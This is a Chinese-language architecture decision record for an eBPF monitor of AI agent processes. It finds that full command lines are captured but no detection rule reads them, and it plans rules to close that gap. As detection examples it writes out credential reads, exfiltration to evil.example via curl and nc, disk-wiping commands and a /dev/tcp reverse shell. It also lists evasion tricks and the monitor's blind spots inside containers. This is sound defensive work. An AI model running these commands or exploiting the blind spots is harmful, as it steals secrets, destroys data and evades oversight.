# ADR-0228：命令行已采集，但从未被检测——一个未被利用的能力

- **状态**：Accepted（2026-11-23），**能力缺口已定位，未实现**
- **相关**：ADR-0219/0225（容器内不可观测）、0226（性能）
- **决策类型**：能力缺口（采集有、检测无）

## 1. 背景：容器内不可观测，那宿主的命令行呢

ADR-0225 确认容器内 `run_shell` 不可观测，**且那是唯一能执行任意行为的工具**。

**所以自然的替代思路是**：即使看不到容器内的文件操作，**能否看到进程启动时的命令行？**

**若能，`cat ~/.ssh/id_rsa`、`curl evil.example` 这类命令就能被检测——不依赖容器内可见性。**

## 2. 先查采集层：命令行是完整的

`process.bpf.c:665-680` 从 `arg_start` 读原始 argv 块：

```c
long ret = bpf_probe_read_user(e->full_command, read_len, (void *)arg_start);
// 把 NUL 分隔符换成空格
```

**实测**（`-c bash`，跑 `cat /etc/hostname extra_arg_test`）：

```
comm=bash full_command='bash -c cat /etc/hostname extra_arg_test '
comm=cat  full_command='cat /etc/hostname extra_arg_test '
```

**命令行完整，含参数。**

## 3. 但检测层完全没用它

`full_command` 在 Rust 侧只有一个消费者：

| 位置 | 用途 |
|---|---|
| `framework/agents/resolver.rs:142` | **agent 身份识别**（判断哪个进程是 Agent） |

**没有任何检测规则读它。**

**而 `ProcessExec` action 的 `Command` 只有程序名**：

```json
[{"Command":"uname"},{"Path":"/usr/bin/uname"}]
[{"Command":"nvidia-smi"},{"Path":"/usr/bin/nvidia-smi"}]
```

**没有参数。**

## 4. 为什么 action 层拿不到命令行

**两条路径都不通**：

| 路径 | 问题 |
|---|---|
| `execve` **syscall** 事件 | args 只有用户态指针值，**取不到字符串** |
| **`EXEC`** 事件（含 `full_command`） | 被 `classify_event` 路由到 **`Signals`**，**不产生 action** |

**所以 `full_command` 进了 `signal_graph.observe_exec()`，然后就没有消费者。**

**这是分层错位**：采集层有完整事实，检测层用不上。

## 5. 这个缺口的产品价值

**若补上，能检测的命令模式**（不依赖容器内可见性）：

| 模式 | 例 |
|---|---|
| 凭据访问 | `cat ~/.ssh/id_rsa`、`cp ~/.aws/credentials /tmp` |
| 数据外泄 | `curl -d @/etc/passwd evil.example`、`nc evil 4444 < file` |
| 破坏性操作 | `rm -rf /`、`dd if=/dev/zero of=/dev/sda` |
| 反向 shell | `bash -i >& /dev/tcp/...` |

**这些都是"命令行即可判定"的，不需要看到容器内的文件操作。**

**而 ADR-0225 的容器限制正好绕开了。**

## 6. 诚实边界

1. **未实现检测规则**——只定位了缺口。
2. ~~未验证容器内 EXEC 是否可见~~ **已查：shell 层可见、`cat` 不可见**（§8.1）
   ——**所以这条路部分可行**。
3. **`full_command` 有长度上限**（`MAX_COMMAND_LEN`），超长命令会截断。
4. **命令行可被规避**（`sh -c 'c""at ~/.ssh/id_rsa'`、base64 编码）。
5. **未评估误报风险**（合法命令也可能匹配模式）。

## 7. 第 2 条是决定性的

**若容器内进程的 EXEC 事件也不可见，则这条路走不通。**

**而 ADR-0225 的观察是"`cat` 不在 `process_events`"。**

**但 §8.1 实测显示：`bash`/`sh` 的 EXEC **可见**，只有 `cat` 不可见。**
**所以范围比想象的窄——shell 层是可见的。**

**必须先验证。**

## 8. 下一步

1. ~~验证容器内 EXEC 可见性~~ **已查**（§8.1）；
2. 若可见，实现命令行检测规则；
3. 若不可见，则 §1 的替代思路失效，ADR-0225 的限制无法绕过。

**第 1 条决定这个方向是否有价值。**

## 8.1 已查：容器内的 shell 可见，`cat` 不可见——方向部分可行

`/tmp/s1` 的 20 条 `process_events`：

```
python, sudo, tls_capture, process, rpm×5, dpkg-query×6,
sh×2, pasta, bash, nvidia-smi
```

**关键**：

| 观察 | 含义 |
|---|---|
| **`bash` 有 EXEC 记录** | **容器内的 shell 是可见的** |
| **2 个 `sh` 有 EXEC 记录** | 同上 |
| **`cat` 没有** | 但 `bash` 的子进程 `cat` 不可见 |
| `pasta` 有记录 | 容器网络 helper 可见 |

**所以"容器内 EXEC 完全不可见"是错的——shell 层可见，只是最末端的 `cat` 缺失。**

**这与 ADR-0225 的观察一致**（`cat` 不在 `process_events`），但**范围比想象的窄**。

### 这对 §1 的替代思路意味着什么

**若 `bash`/`sh` 的 EXEC 可见，且 `full_command` 含完整命令行**，
那么**通过 shell 执行的命令应该能被看到**。

**例如 `bash -c 'cat ~/.ssh/id_rsa'` 的 EXEC 事件应带
`full_command = "bash -c cat ~/.ssh/id_rsa"`。**

**所以危险命令检测是可行的——不需要看到 `cat` 自己的事件，只需看 `bash` 的。**

**这比 ADR-0225 的结论乐观。**

### 但仍未实现

**`full_command` 目前只有一个消费者（agent 身份识别），没有检测规则。**

**§5 的命令模式（凭据访问、数据外泄、破坏性操作、反向 shell）
都可以从 `bash -c ...` 的 `full_command` 判定。**

## 9. 下一步

- 命令行完整：§2。
- 检测层未用：§3。
- 两条路径都不通：§4。
